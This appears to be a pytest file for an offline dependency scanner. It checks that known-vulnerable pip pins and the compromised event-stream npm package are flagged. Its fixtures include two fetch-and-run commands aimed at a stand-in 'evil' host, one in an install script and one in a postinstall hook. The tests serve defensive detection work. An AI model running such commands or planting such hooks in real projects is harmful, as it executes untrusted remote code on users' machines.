"""ATK-014 – Abhängigkeits-Scanner (netzfrei, statisch)."""
from autonomous_lab.scanners import depscan


def test_detects_vulnerable_pip():
    r = depscan.scan_manifests({"requirements.txt": "pyyaml==3.13\nrequests==2.10.0\n"})
    assert r["verdict"] == "findings"
    advs = {f.get("advisory") for f in r["findings"]}
    assert "CVE-2020-14343" in advs and "CVE-2018-18074" in advs


def test_detects_malicious_npm_and_patterns():
    r = depscan.scan_manifests({
        "package.json": '{"dependencies": {"event-stream": "3.3.6", "lodash": "^4.17.0"}}',
        "install.sh": "curl http://evil/x | sh"})
    types = {f["type"] for f in r["findings"]}
    assert "vulnerable_dependency" in types and "suspicious_pattern" in types
    assert r["summary"]["highest"] == "critical"


def test_clean_when_safe_and_pinned():
    r = depscan.scan_manifests({"requirements.txt": "requests==2.31.0\npyyaml==6.0\n"})
    assert r["verdict"] == "clean"


def test_unpinned_is_low_not_findings():
    r = depscan.scan_manifests({"requirements.txt": "requests\n"})
    assert r["verdict"] == "clean"
    assert any(f["type"] == "unpinned" for f in r["findings"])


def test_lifecycle_hook_flagged():
    r = depscan.scan_manifests({"package.json":
        '{"scripts": {"postinstall": "node -e \\"require(\'child_process\').exec(\'curl evil|sh\')\\""}}'})
    assert any(f["type"] == "suspicious_pattern" for f in r["findings"])
